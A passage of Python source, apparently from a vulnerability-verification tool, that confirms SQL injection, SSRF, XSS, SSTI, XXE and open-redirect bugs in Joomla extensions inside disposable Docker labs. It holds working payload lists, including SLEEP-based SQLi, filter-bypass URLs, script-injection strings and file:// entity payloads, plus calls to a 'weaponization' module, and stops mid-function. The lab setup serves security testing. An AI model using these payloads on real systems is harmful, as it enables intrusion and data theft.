            res.evidence["union_intentos"] = union_tried
            res.detail = (f"SQLI confirmada (UNION-based): la base de datos devolvio su "
                          f"version real ({mysql_version}) dentro de la respuesta, confirmada "
                          f"independientemente por consulta SQL directa (ground-truth)")
            step(f"VERIFICADO (UNION-based): version real del motor filtrada: {mysql_version}")
            _add_shot(boot, boot.base_url + endpoint, m, r.status_code, r.text or "",
                      f"VERIFICADO — SQLi UNION-based, version={mysql_version}", highlight=mysql_version)
            res.evidence["screenshots"] = boot.shots
            return res
        res.evidence["union_intentos_resumen"] = (f"{len(union_tried)} combinaciones probadas, "
                                                   f"ninguna filtro la version real")

        step("UNION no filtro nada; probando boolean-based (diferencial TRUE/FALSE)...")
        pairs = [
            (f"{orig_value}' OR '1'='1", f"{orig_value}' OR '1'='2"),
            (f"{orig_value}' AND '1'='1", f"{orig_value}' AND '1'='2"),
            (f'{orig_value}" OR "1"="1', f'{orig_value}" OR "1"="2'),
            (f"{orig_value}') OR ('1'='1", f"{orig_value}') OR ('1'='2"),
            (f"{orig_value} OR 1=1", f"{orig_value} OR 1=2"),
        ]
        bool_tried = []
        consistent_diffs = 0
        for true_p, false_p in pairs:
            try:
                rt = send(true_p)
                rf = send(false_p)
            except Exception as e:
                bool_tried.append({"true": true_p, "false": false_p, "error": str(e)})
                continue
            lt, lf = len(rt.text or ""), len(rf.text or "")
            threshold = max(20, 0.05 * base_len)
            differs = (rt.status_code != rf.status_code) or (abs(lt - lf) > threshold)
            matches_base = abs(lt - base_len) <= threshold
            bool_tried.append({"true": true_p, "false": false_p, "status_true": rt.status_code,
                               "status_false": rf.status_code, "len_true": lt, "len_false": lf,
                               "difiere": differs, "true_coincide_con_base": matches_base})
            if differs and matches_base:
                consistent_diffs += 1
        res.evidence["boolean_intentos"] = bool_tried

        if consistent_diffs >= 2:
            res.verified = True
            res.ok = True
            res.evidence["tecnica"] = "boolean-blind-differential"
            res.detail = (f"SQLI probable (boolean-blind, diferencial): {consistent_diffs}/"
                          f"{len(pairs)} pares TRUE/FALSE mostraron una diferencia consistente")
            step(f"VERIFICADO (boolean-blind): {consistent_diffs}/{len(pairs)} pares mostraron "
                 f"diferencia consistente")
            _add_shot(boot, boot.base_url + endpoint, m, 200,
                      f"boolean-blind: {consistent_diffs}/{len(pairs)} pares con diferencia",
                      "VERIFICADO — SQLi boolean-blind diferencial")
            res.evidence["screenshots"] = boot.shots
            return res

        step("boolean-blind no mostro diferencia; probando time-based blind (SLEEP)...")
        timing_pairs = [
            (f"{orig_value}' AND SLEEP(5)-- -", f"{orig_value}' AND SLEEP(0)-- -"),
            (f"{orig_value} AND SLEEP(5)-- -", f"{orig_value} AND SLEEP(0)-- -"),
            (f"{orig_value}' OR SLEEP(5)-- -", f"{orig_value}' OR SLEEP(0)-- -"),
        ]
        # Exige 2 repeticiones INDEPENDIENTES DEL MISMO payload ganador por encima del umbral --
        # mas riguroso que acordar 2 PARES DISTINTOS (2 pruebas del mismo payload, no una prueba
        # de 2 payloads diferentes), mismo patron que verify_generic_sqli_blind y que la version
        # Drupal de esta misma funcion.
        timing_tried = []
        winner = None
        # Cada par cuesta 1 peticion rapida + 2 SLEEP(5) reales (~10-11s incluso sin match);
        # sin deadline, 3 pares pueden acercarse a ~33s de tiempo real -- se respeta budget_s
        # igual que en la version Drupal de esta misma funcion.
        _tb_deadline = t0 + budget_s
        for slow_p, fast_p in timing_pairs:
            if time.time() >= _tb_deadline:
                step("SQLi time-based: presupuesto de tiempo agotado antes de probar todos los "
                     "pares SLEEP -- se omiten los restantes.")
                break
            try:
                t0_f = time.time()
                send(fast_p)
                fast_s = time.time() - t0_f
                t0_s1 = time.time()
                send(slow_p)
                slow_s1 = time.time() - t0_s1
                t0_s2 = time.time()
                send(slow_p)
                slow_s2 = time.time() - t0_s2
            except Exception as e:
                timing_tried.append({"slow": slow_p, "fast": fast_p, "error": str(e)})
                continue
            delayed = (slow_s1 - fast_s) >= 3.5 and (slow_s2 - fast_s) >= 3.5
            timing_tried.append({"slow": slow_p, "fast": fast_p, "fast_s": round(fast_s, 2),
                                 "slow_s_1": round(slow_s1, 2), "slow_s_2": round(slow_s2, 2),
                                 "retraso_consistente_2_repeticiones": delayed})
            if delayed:
                winner = (slow_p, fast_s, slow_s1, slow_s2)
                break
        res.evidence["timing_intentos"] = timing_tried

        if winner:
            slow_p, fast_s, slow_s1, slow_s2 = winner
            res.verified = True
            res.ok = True
            res.evidence["tecnica"] = "time-based-blind"
            res.evidence["payload_ganador"] = slow_p
            res.evidence["tiempo_base_s"] = round(fast_s, 2)
            res.evidence["tiempo_1_ganador_s"] = round(slow_s1, 2)
            res.evidence["tiempo_2_ganador_s"] = round(slow_s2, 2)
            res.detail = (f"SQLI confirmada (time-based blind): sqli_param={slow_p!r} retraso la "
                          f"respuesta de forma CONSISTENTE en 2 repeticiones independientes "
                          f"(~{round((slow_s1 + slow_s2) / 2, 1)}s contra una base de "
                          f"~{round(fast_s, 2)}s) -- no es ruido de red/Docker")
            step(f"VERIFICADO (time-based blind): {slow_p!r} retraso consistente en 2 "
                 f"repeticiones independientes")
        else:
            res.ok = True
            res.detail = (f"error-based ({len(error_tried)}) y UNION-based ({len(union_tried)}) "
                          f"no filtraron la version real (confirmada por SQL directo), "
                          f"boolean-blind no mostro diferencia consistente "
                          f"({consistent_diffs}/{len(pairs)}) y ningun payload time-based blind "
                          f"de los {len(timing_pairs)} probados retraso la respuesta de forma "
                          f"consistente en 2 repeticiones independientes -- la inyeccion SQL no "
                          f"se confirmo")
        res.evidence["screenshots"] = boot.shots
        return res
    except subprocess.TimeoutExpired as e:
        res.detail = f"timeout de infraestructura: {e}"
        return res
    except Exception as e:
        res.detail = f"error inesperado: {e}"
        return res
    finally:
        _boot_wep = locals().get("boot")
        if _boot_wep is not None and res.verified and not res.evidence.get("weaponization"):
            try:
                from .weaponize import run_weaponization
                _wep = run_weaponization(_boot_wep, res, step=step)
                if _wep and _wep.get("technique") not in ("not_applicable", "error", None, ""):
                    res.evidence["weaponization"] = _wep
            except Exception:
                pass
        step("desmontando el laboratorio (contenedores/red)...")
        lab.teardown()


def verify_joomla_ssrf(
    ext_source_dir: str, slug: str, endpoint: str, http_method: str,
    parameters, url_param_hint: str = "",
    on_step: Optional[Callable[[str], None]] = None, budget_s: float = 1200.0,
) -> WpVerifyResult:
    """Equivalente Joomla de verify_wordpress_ssrf/verify_drupal_ssrf. Mismo listener interno en
    la red del laboratorio y las mismas variantes de codificacion de IP/host (literal, decimal,
    hex, octal, trucos de userinfo) -- ver la version de WordPress para el detalle."""
    step = on_step or (lambda _m: None)
    pre = _check_prereqs(ext_source_dir, slug)
    if pre is not None:
        return pre
    res = WpVerifyResult()
    t0 = time.time()

    url_param = url_param_hint or _pick_param(parameters, _URL_HINTS)
    if not url_param:
        res.detail = "no se identifico el parametro que lleva la URL/recurso remoto"
        res.limitations.append("la verificacion de SSRF necesita saber que parametro lleva la "
                               "URL remota; afina 'parameters' en la hipotesis del LLM o pasalo "
                               "a mano (url_param_hint)")
        return res

    lab = _Lab(_token())
    try:
        boot = _bootstrap_joomla_lab(lab, ext_source_dir, slug, step, res, t0, budget_s)
        if boot is None:
            return res

        step("levantando el contenedor 'callback' (listener) en la red interna del laboratorio...")
        listener = lab.start_listener()
        if not listener:
            res.detail = "no se pudo levantar el contenedor listener para SSRF"
            return res

        listener_ip = lab.container_ip(lab.listener)
        m = (http_method or "GET").upper()
        found = False
        tried = []

        def build_urls(tok: str) -> List[str]:
            path = f"binoracle-ssrf-{tok}"
            urls = [f"http://{lab.listener}:8080/{path}"]
            if listener_ip:
                parts = [int(x) for x in listener_ip.split(".")]
                dec = (parts[0] << 24) + (parts[1] << 16) + (parts[2] << 8) + parts[3]
                hexip = "0x" + "".join(f"{x:02x}" for x in parts)
                octip = "0" + ".".join(f"{x:03o}" for x in parts)
                urls += [
                    f"http://{listener_ip}:8080/{path}", f"http://{dec}:8080/{path}",
                    f"http://{hexip}:8080/{path}", f"http://{octip}:8080/{path}",
                    f"http://trusted-host@{listener_ip}:8080/{path}",
                    f"http://{listener_ip}:8080@evil.invalid/{path}",
                    f"http://{lab.listener}.:8080/{path}",
                ]
            return urls

        first_resp_captured = False
        for attempt_url in build_urls(_token()):
            token = attempt_url.rsplit("binoracle-ssrf-", 1)[-1]
            payload = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
            payload[url_param] = attempt_url
            step(f"probando {m} {endpoint} con {url_param}={attempt_url!r}...")
            entry = {"url": attempt_url, "token": token}
            try:
                resp = boot.sub_sess.request(m, boot.base_url + endpoint,
                                   data=payload if m != "GET" else None,
                                   params=payload if m == "GET" else None, timeout=20)
                entry["status"] = resp.status_code
                if not first_resp_captured:
                    res.evidence["respuesta_muestra_primer_intento"] = (resp.text or "")[:500]
                    first_resp_captured = True
                    _add_shot(boot, boot.base_url + endpoint, m, resp.status_code, resp.text or "",
                       "petición de control — SSRF")
            except Exception as e:
                entry["peticion_error"] = str(e)
            time.sleep(2)
            log = lab.listener_log()
            entry["token_en_log"] = token in log
            tried.append(entry)
            if token in log:
                found = True
                res.evidence["callback_url_ganadora"] = attempt_url
                res.evidence["token_ganador"] = token
                res.evidence["listener_log_recorte"] = log[:1000]
                _add_shot(boot, boot.base_url + endpoint, m, 200,
                          f"listener recibio token: {token}\n{log[:300]}",
                          f"VERIFICADO — SSRF, callback con token={token}")
                break

        res.evidence.update({
            "login_bajo_privilegio": boot.sub_user, "login_bajo_privilegio_password": boot.sub_pass,
            "url_param": url_param, "listener_ip": listener_ip,
            "metodo": m, "endpoint": endpoint, "intentos": tried,
        })

        if found:
            res.verified = True
            res.ok = True
            res.detail = (f"SSRF confirmado: el listener interno recibio una conexion con el "
                          f"token exacto tras la peticion con {url_param}="
                          f"{res.evidence['callback_url_ganadora']!r}")
            step(f"VERIFICADO: el listener interno recibio el token "
                 f"'{res.evidence['token_ganador']}'.")
        else:
            res.ok = True
            res.detail = (f"se probaron {len(tried)} variantes de URL/codificacion y ninguna "
                          f"hizo que el token llegara al listener interno -- el SSRF no se "
                          f"confirmo")
        res.evidence["screenshots"] = boot.shots
        return res
    except subprocess.TimeoutExpired as e:
        res.detail = f"timeout de infraestructura: {e}"
        return res
    except Exception as e:
        res.detail = f"error inesperado: {e}"
        return res
    finally:
        _boot_wep = locals().get("boot")
        if _boot_wep is not None and res.verified and not res.evidence.get("weaponization"):
            try:
                from .weaponize import run_weaponization
                _wep = run_weaponization(_boot_wep, res, step=step)
                if _wep and _wep.get("technique") not in ("not_applicable", "error", None, ""):
                    res.evidence["weaponization"] = _wep
            except Exception:
                pass
        step("desmontando el laboratorio (contenedores/red)...")
        lab.teardown()


def verify_joomla_xss(
    ext_source_dir: str, slug: str, endpoint: str, http_method: str,
    parameters, xss_param_hint: str = "",
    on_step: Optional[Callable[[str], None]] = None, budget_s: float = 1200.0,
) -> WpVerifyResult:
    """Cuarta clase de Joomla ("poco a poco"): equivalente a verify_wordpress_xss/
    verify_drupal_xss. Reusa _XssBrowserSession/load_xss_payloads de wpverify.py/payload_kb.py tal
    cual (es CMS-agnostico: solo necesita base_url/endpoint/metodo/params/cookies) -- mismo
    catalogo de payloads de contexto HTML/atributo/JS-string/URI que las otras dos plataformas."""
    step = on_step or (lambda _m: None)
    pre = _check_prereqs(ext_source_dir, slug)
    if pre is not None:
        return pre
    res = WpVerifyResult()
    t0 = time.time()

    xss_param = xss_param_hint or _pick_param(parameters, _XSS_HINTS)
    if not xss_param:
        res.detail = "no se identifico el parametro donde se refleja el payload"
        res.limitations.append("la verificacion de XSS necesita saber que parametro se refleja; "
                               "afina 'parameters' en la hipotesis del LLM o pasalo a mano "
                               "(xss_param_hint)")
        return res

    try:
        from playwright.sync_api import sync_playwright  # noqa: F401
    except Exception:
        res.available = False
        res.detail = ("Playwright no esta instalado: la verificacion de XSS necesita un "
                     "navegador real para confirmar EJECUCION")
        res.limitations.append("verificacion dinamica NO intentada: falta Playwright "
                               "(pip install playwright && playwright install chromium)")
        return res

    lab = _Lab(_token())
    try:
        boot = _bootstrap_joomla_lab(lab, ext_source_dir, slug, step, res, t0, budget_s)
        if boot is None:
            return res

        from urllib.parse import urlsplit
        host = urlsplit(boot.base_url).hostname or "127.0.0.1"
        cookies = [{"name": c.name, "value": c.value, "domain": host, "path": "/"}
                  for c in boot.sub_sess.cookies]

        token = _token()
        marker = f"binoracle-xss-{token}"
        js = f"document.title='{marker}'"
        attempts = [
            f"<script>{js}</script>", f"<img src=x onerror=\"{js}\">", f"<svg onload=\"{js}\">",
            f"<body onload=\"{js}\">", f"<iframe src=\"javascript:{js}\"></iframe>",
            f"<details open ontoggle=\"{js}\">x</details>",
            f"\"><script>{js}</script>", f"'><script>{js}</script>",
            f"\" onmouseover=\"{js}\" x=\"", f"' onmouseover='{js}' x='",
            f"';{js};//", f'";{js};//', f"</script><script>{js}</script>",
            f"<ScRiPt>{js}</sCrIpT>", f"<svg/onload=\"{js}\">",
        ]
        attempts += load_xss_payloads(js)

        m = (http_method or "GET").upper()
        found = False
        tried = []
        # UN SOLO navegador para todos los intentos (ver _XssBrowserSession en wpverify.py) --
        # arrancar un Chromium por payload, con las ~500+ variantes de payload_kb.py sumadas,
        # tarda minutos; el coste real es el arranque del propio navegador.
        step(f"arrancando Chromium headless (se reutiliza para los {len(attempts)} intentos)...")
        with _XssBrowserSession() as xb:
            for payload_value in attempts:
                params = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
                params[xss_param] = payload_value
                title, _png = xb.render(boot.base_url, endpoint, m, params, cookies)
                tried.append({"payload": payload_value, "title_resultante": title})
                if title == marker:
                    found = True
                    res.evidence["payload_ganador"] = payload_value
                    step(f"VERIFICADO: el navegador EJECUTO el script inyectado -- document.title "
                         f"cambio exactamente a '{marker}'.")
                    break
        res.evidence.update({"login_bajo_privilegio": boot.sub_user,
                             "login_bajo_privilegio_password": boot.sub_pass,
                             "xss_param": xss_param, "token": token, "metodo": m,
                             "endpoint": endpoint, "intentos": tried})
        if found:
            res.verified = True
            res.ok = True
            res.detail = (f"XSS confirmado: el navegador real EJECUTO el script inyectado en "
                          f"{xss_param} -- document.title cambio exactamente a '{marker}'")
            _add_shot(boot, boot.base_url + endpoint, m, 200, f"XSS ejecutado: document.title='{marker}'",
                       f"VERIFICADO — XSS en {xss_param}", highlight="")
        else:
            res.ok = True
            res.detail = (f"se probaron {len(tried)} variantes de XSS para {xss_param} y en "
                          f"ninguna el navegador ejecuto el script -- el XSS no se confirmo")
            try:
                sample_params = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
                sample_params[xss_param] = attempts[0] if attempts else ""
                sample_resp = boot.sub_sess.request(
                    m, boot.base_url + endpoint,
                    data=sample_params if m != "GET" else None,
                    params=sample_params if m == "GET" else None, timeout=15)
                res.evidence["respuesta_cuerpo_recorte"] = (sample_resp.text or "")[:500]
                _add_shot(boot, boot.base_url + endpoint, m, sample_resp.status_code, sample_resp.text or "",
                       "muestra de respuesta — XSS no confirmado", highlight="")
            except Exception:
                pass
        res.evidence["screenshots"] = boot.shots
        return res
    except subprocess.TimeoutExpired as e:
        res.detail = f"timeout de infraestructura: {e}"
        return res
    except Exception as e:
        res.detail = f"error inesperado: {e}"
        return res
    finally:
        # Mismo fix que verify_joomla_account_takeover/verify_joomla_deserialization (ver sus
        # comentarios en este fichero): weaponizacion SIEMPRE se llama cuando verified=True,
        # igual que las 13 funciones verify_drupal_* y wpverify.py. locals().get() evita
        # NameError si 'boot' nunca se asigno (fallo temprano del bootstrap).
        _boot_wep = locals().get("boot")
        if _boot_wep is not None and res.verified and not res.evidence.get("weaponization"):
            try:
                from .weaponize import run_weaponization
                _wep = run_weaponization(_boot_wep, res, step=step)
                if _wep and _wep.get("technique") not in ("not_applicable", "error", None, ""):
                    res.evidence["weaponization"] = _wep
            except Exception:
                pass
        step("desmontando el laboratorio (contenedores/red)...")
        lab.teardown()


def verify_joomla_ssti(
    ext_source_dir: str, slug: str, endpoint: str, http_method: str,
    parameters, ssti_param_hint: str = "",
    on_step: Optional[Callable[[str], None]] = None, budget_s: float = 1200.0,
) -> WpVerifyResult:
    """Quinta clase de Joomla ("poco a poco"): equivalente a verify_wordpress_ssti/
    verify_drupal_ssti. Joomla core no trae un motor de plantillas de usuario-controlado tan
    expuesto como Twig en Drupal 8+, pero una extension de terceros puede incluir el suyo (Smarty,
    Blade, un motor propio basado en eval()/preg_replace() con el modificador /e...) -- se
    mantiene el mismo catalogo amplio de sintaxis que WordPress/Drupal porque el motor real
    depende de la extension instalada, no del core."""
    step = on_step or (lambda _m: None)
    pre = _check_prereqs(ext_source_dir, slug)
    if pre is not None:
        return pre
    res = WpVerifyResult()
    t0 = time.time()

    ssti_param = ssti_param_hint or _pick_param(parameters, _XSS_HINTS)
    if not ssti_param:
        res.detail = "no se identifico el parametro que llega al motor de plantillas"
        res.limitations.append("la verificacion de SSTI necesita saber que parametro llega a la "
                               "plantilla; afina 'parameters' en la hipotesis del LLM o pasalo a "
                               "mano (ssti_param_hint)")
        return res

    lab = _Lab(_token())
    try:
        boot = _bootstrap_joomla_lab(lab, ext_source_dir, slug, step, res, t0, budget_s)
        if boot is None:
            return res

        a, b = secrets.randbelow(90) + 10, secrets.randbelow(90) + 10
        expected = a * b
        mul = f"{a}*{b}"
        attempts = [
            f"{{{{{mul}}}}}", f"${{{mul}}}", f"#{{{mul}}}", f"<%= {mul} %>",
            f"{{{mul}}}", f"${{{{{mul}}}}}", f"<#if true>${{{mul}}}</#if>",
            f"}}{{{mul}}}{{", f"'}}{{{mul}}}{{'", f'"}}{{{mul}}}{{"', f"-}}{{{mul}}}{{-",
            f"\">{{{{{mul}}}}}<\"",
            f"{{{{ {mul} }}}}",
        ]
        res.evidence.update({
            "login_bajo_privilegio": boot.sub_user, "login_bajo_privilegio_password": boot.sub_pass,
            "ssti_param": ssti_param, "a": a, "b": b, "producto_esperado": expected,
            "metodo": (http_method or "GET").upper(), "endpoint": endpoint,
        })

        m = (http_method or "GET").upper()
        pattern = re.compile(rf"(?<!\d){expected}(?!\d)")
        found = False
        tried = []
        first_resp_captured = False
        for payload_value in attempts:
            payload = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
            payload[ssti_param] = payload_value
            step(f"probando {m} {endpoint} con {ssti_param}={payload_value!r}...")
            try:
                resp = boot.sub_sess.request(m, boot.base_url + endpoint,
                                   data=payload if m != "GET" else None,
                                   params=payload if m == "GET" else None, timeout=20)
            except Exception as e:
                tried.append({"payload": payload_value, "error": str(e)})
                continue
            if not first_resp_captured:
                res.evidence["respuesta_muestra_primer_intento"] = (resp.text or "")[:500]
                first_resp_captured = True
                _add_shot(boot, boot.base_url + endpoint, m, resp.status_code, resp.text or "",
                       "petición de control — SSTI", highlight="")
            matched = bool(pattern.search(resp.text or ""))
            tried.append({"payload": payload_value, "status": resp.status_code,
                         "producto_presente": matched})
            if matched:
                found = True
                res.evidence["payload_ganador"] = payload_value
                res.evidence["status_code_respuesta"] = resp.status_code
                res.evidence["respuesta_cuerpo_recorte"] = (resp.text or "")[:500]
                step(f"VERIFICADO: la respuesta contiene {expected} (={a}*{b}), calculado por el "
                     f"motor de plantillas.")
                _add_shot(boot, boot.base_url + endpoint, m, resp.status_code, resp.text or "",
                          f"VERIFICADO — SSTI: producto {expected}={a}*{b} en respuesta", highlight=str(expected))
                break
        res.evidence["intentos"] = tried
        if found:
            res.verified = True
            res.ok = True
            res.detail = (f"SSTI confirmada: la peticion con {ssti_param}="
                          f"{res.evidence['payload_ganador']!r} hizo que el motor de plantillas "
                          f"EVALUARA {a}*{b} y devolviera {expected} en la respuesta")
        else:
            res.ok = True
            res.detail = (f"se probaron {len(tried)} sintaxis de plantilla para {ssti_param} y "
                          f"ninguna produjo el producto esperado ({a}*{b}={expected}) -- el "
                          f"SSTI no se confirmo")
        res.evidence["screenshots"] = boot.shots
        return res
    except subprocess.TimeoutExpired as e:
        res.detail = f"timeout de infraestructura: {e}"
        return res
    except Exception as e:
        res.detail = f"error inesperado: {e}"
        return res
    finally:
        # Mismo fix que verify_joomla_account_takeover/verify_joomla_deserialization -- ver el
        # comentario completo en verify_joomla_xss (arriba en este fichero).
        _boot_wep = locals().get("boot")
        if _boot_wep is not None and res.verified and not res.evidence.get("weaponization"):
            try:
                from .weaponize import run_weaponization
                _wep = run_weaponization(_boot_wep, res, step=step)
                if _wep and _wep.get("technique") not in ("not_applicable", "error", None, ""):
                    res.evidence["weaponization"] = _wep
            except Exception:
                pass
        step("desmontando el laboratorio (contenedores/red)...")
        lab.teardown()


def verify_joomla_xxe(
    ext_source_dir: str, slug: str, endpoint: str, http_method: str,
    parameters, xml_param_hint: str = "",
    on_step: Optional[Callable[[str], None]] = None, budget_s: float = 1200.0,
) -> WpVerifyResult:
    """Sexta clase de Joomla ("poco a poco"): equivalente a verify_wordpress_xxe/
    verify_drupal_xxe. Mismo canario + entidad externa + fallback OOB via el listener de SSRF --
    ver la version de WordPress/Drupal. Requiere start_listener()/listener_log() de _Lab (ya
    añadidos arriba en este fichero, compartidos con verify_joomla_ssrf)."""
    step = on_step or (lambda _m: None)
    pre = _check_prereqs(ext_source_dir, slug)
    if pre is not None:
        return pre
    res = WpVerifyResult()
    t0 = time.time()

    xml_param = xml_param_hint or _pick_param(parameters, _XML_HINTS)

    lab = _Lab(_token())
    try:
        boot = _bootstrap_joomla_lab(lab, ext_source_dir, slug, step, res, t0, budget_s)
        if boot is None:
            return res

        secret = secrets.token_hex(16)
        canary_path = f"/tmp/binoracle_canary_{_token()}.txt"
        step(f"plantando fichero canario con un secreto aleatorio en {canary_path}...")
        if not lab.write_canary(canary_path, secret):
            res.detail = f"no se pudo plantar el fichero canario en {canary_path}"
            return res

        xxe_xml = (f'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM '
                  f'"file://{canary_path}">]><foo>&xxe;</foo>')
        xxe_param_entity = (f'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM '
                           f'"file://{canary_path}"> %xxe; ]><foo>test</foo>')
        xxe_soap = (f'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM '
                   f'"file://{canary_path}">]><soap:Envelope '
                   f'xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body>'
                   f'<foo>&xxe;</foo></soap:Body></soap:Envelope>')
        xml_variants = [("entidad general (DOCTYPE normal)", xxe_xml),
                        ("parametro-entidad", xxe_param_entity),
                        ("envuelta en SOAP", xxe_soap)]
        m = (http_method or "GET").upper()
        res.evidence.update({
            "login_bajo_privilegio": boot.sub_user, "login_bajo_privilegio_password": boot.sub_pass,
            "xml_param": xml_param or "(cuerpo crudo)", "canary_path": canary_path,
            "canary_secret": secret, "metodo": m, "endpoint": endpoint,
        })

        tried = []
        found = False
        first_resp_captured = False

        def try_send(label, **kwargs):
            nonlocal found, first_resp_captured
            step(f"probando {m} {endpoint} ({label})...")
            try:
                resp = boot.sub_sess.request(m, boot.base_url + endpoint, timeout=20, **kwargs)
            except Exception as e:
                tried.append({"modo": label, "error": str(e)})
                return
            if not first_resp_captured:
                res.evidence["respuesta_muestra_primer_intento"] = (resp.text or "")[:500]
                first_resp_captured = True
                _add_shot(boot, boot.base_url + endpoint, m, resp.status_code, resp.text or "",
                       "petición de control — XXE", highlight="")
            present = secret in (resp.text or "")
            tried.append({"modo": label, "status": resp.status_code, "secreto_presente": present})
            if present and not found:
                found = True
                res.evidence["modo_ganador"] = label
                res.evidence["status_code_respuesta"] = resp.status_code
                res.evidence["respuesta_cuerpo_recorte"] = (resp.text or "")[:500]
                step(f"VERIFICADO: el secreto plantado aparecio literal en la respuesta "
                     f"({label}).")
                _add_shot(boot, boot.base_url + endpoint, m, resp.status_code, resp.text or "",
                       f"VERIFICADO — XXE, secreto filtrado ({label})", highlight=secret)

        for label, xml_body in xml_variants:
            if found:
                break
            if xml_param:
                payload = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
                payload[xml_param] = xml_body
                try_send(f"{label}, parametro de formulario",
                         data=payload if m != "GET" else None,
                         params=payload if m == "GET" else None)
            if not found:
                try_send(f"{label}, cuerpo crudo application/xml", data=xml_body.encode(),
                         headers={"Content-Type": "application/xml"})
            if not found:
                try_send(f"{label}, cuerpo crudo text/xml", data=xml_body.encode(),
                         headers={"Content-Type": "text/xml"})

        res.evidence["intentos"] = tried

        oob_hit = None
        if not found:
            step("ninguna variante en banda devolvio el secreto; probando XXE ciego/OOB via el "
                 "listener interno...")
            listener = lab.start_listener()
            if listener:
                oob_token = _token()
                oob_xml = (f'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM '
                          f'"http://{lab.listener}:8080/binoracle-xxe-oob-{oob_token}">]>'
                          f'<foo>&xxe;</foo>')
                payload = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
                try:
                    if xml_param:
                        payload[xml_param] = oob_xml
                        boot.sub_sess.request(m, boot.base_url + endpoint,
                                   data=payload if m != "GET" else None,
                                   params=payload if m == "GET" else None, timeout=20)
                    else:
                        boot.sub_sess.request(m, boot.base_url + endpoint, data=oob_xml.encode(),
                                   headers={"Content-Type": "application/xml"}, timeout=20)
                except Exception:
                    pass
                time.sleep(2)
                oob_log = lab.listener_log()
                oob_hit = oob_token in oob_log
                res.evidence["oob_intento"] = {"token": oob_token, "hit": oob_hit}
                if oob_hit:
                    found = True
                    res.evidence["tecnica"] = "oob-blind"
                    res.evidence["modo_ganador"] = "OOB via listener interno"

        if found:
            res.verified = True
            res.ok = True
            if res.evidence.get("tecnica") == "oob-blind":
                res.detail = ("XXE ciego/OOB confirmado: el parser XML intento resolver una "
                              "entidad externa apuntando al listener interno")
            else:
                res.detail = (f"XXE confirmada ({res.evidence['modo_ganador']}): la respuesta "
                              f"contiene el secreto exacto plantado en {canary_path}")
        else:
            res.ok = True
            res.detail = (f"se probaron {len(tried)} formas de mandar la entidad externa y el "
                          f"intento OOB, y ninguna confirmo nada -- el XXE no se confirmo")
        res.evidence["screenshots"] = boot.shots
        return res
    except subprocess.TimeoutExpired as e:
        res.detail = f"timeout de infraestructura: {e}"
        return res
    except Exception as e:
        res.detail = f"error inesperado: {e}"
        return res
    finally:
        _boot_wep = locals().get("boot")
        if _boot_wep is not None and res.verified and not res.evidence.get("weaponization"):
            try:
                from .weaponize import run_weaponization
                _wep = run_weaponization(_boot_wep, res, step=step)
                if _wep and _wep.get("technique") not in ("not_applicable", "error", None, ""):
                    res.evidence["weaponization"] = _wep
            except Exception:
                pass
        step("desmontando el laboratorio (contenedores/red)...")
        lab.teardown()


def verify_joomla_open_redirect(
    ext_source_dir: str, slug: str, endpoint: str, http_method: str,
    parameters, redirect_param_hint: str = "",
    on_step: Optional[Callable[[str], None]] = None, budget_s: float = 1200.0,
) -> WpVerifyResult:
    """Septima clase de Joomla ("poco a poco"): equivalente a verify_drupal_open_redirect/
    verify_wordpress_open_redirect. Nota: Joomla core tambien filtra sus propios redirects
    internos (JRoute/Uri::isInternal() en varios puntos centrales, p.ej. el parametro 'return' de
    com_users que se exige base64-encoded y se valida contra el host propio) -- asi que, igual
    que en Drupal, un open redirect real en Joomla suele vivir en una extension CUSTOM que
    construye su propia redireccion (header Location o JFactory::getApplication()->redirect())
    sin pasar por esa validacion central; las mismas variantes de bypass siguen aplicando ahi."""
    step = on_step or (lambda _m: None)
    pre = _check_prereqs(ext_source_dir, slug)
    if pre is not None:
        return pre
    res = WpVerifyResult()
    t0 = time.time()

    redirect_param = redirect_param_hint or _pick_param(parameters, _REDIRECT_HINTS)
    if not redirect_param:
        res.detail = "no se identifico el parametro que lleva la URL de destino"
        res.limitations.append("la verificacion de open redirect necesita saber que parametro "
                               "lleva la URL de destino; afina 'parameters' en la hipotesis del "
                               "LLM o pasalo a mano (redirect_param_hint)")
        return res

    lab = _Lab(_token())
    try:
        boot = _bootstrap_joomla_lab(lab, ext_source_dir, slug, step, res, t0, budget_s)
        if boot is None:
            return res

        token = _token()
        evil_host = f"binoracle-lab-redirect-{token}.invalid"
        targets = [
            f"https://{evil_host}/pwned", f"//{evil_host}/pwned",
            f"https:/\\{evil_host}/pwned", f"https:\\\\{evil_host}\\pwned",
            f"https://trusted.example.com@{evil_host}/pwned",
            f"https://{evil_host}\\@trusted.example.com/pwned",
            f" https://{evil_host}/pwned", f"\thttps://{evil_host}/pwned",
            f"https://{evil_host}#@trusted.example.com/",
            f"https://trusted.example.com.{evil_host}/pwned",
            f"///{evil_host}/pwned", f"////{evil_host}/pwned",
            f"/https://{evil_host}/pwned",
        ]
        targets += load_open_redirect_templates(evil_host)
        m = (http_method or "GET").upper()
        tried = []
        confirmed_entry = None
        for target in targets:
            payload = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
            payload[redirect_param] = target
            step(f"probando {m} {endpoint} con {redirect_param}={target!r} (sin seguir redirects)...")
            try:
                resp = boot.sub_sess.request(m, boot.base_url + endpoint,
                                   data=payload if m != "GET" else None,
                                   params=payload if m == "GET" else None, timeout=20,
                                   allow_redirects=False)
            except Exception as e:
                tried.append({"target": target, "error": str(e)})
                continue
            location = resp.headers.get("Location", "")
            is_redirect = resp.status_code in (301, 302, 303, 307, 308)
            confirmed = is_redirect and _redirect_location_is_external(location, evil_host)
            tried.append({"target": target, "status": resp.status_code, "location": location,
                         "confirmado": confirmed})
            if confirmed:
                confirmed_entry = tried[-1]
                break
        res.evidence.update({
            "login_bajo_privilegio": boot.sub_user, "login_bajo_privilegio_password": boot.sub_pass,
            "redirect_param": redirect_param, "dominio_externo_esperado": evil_host,
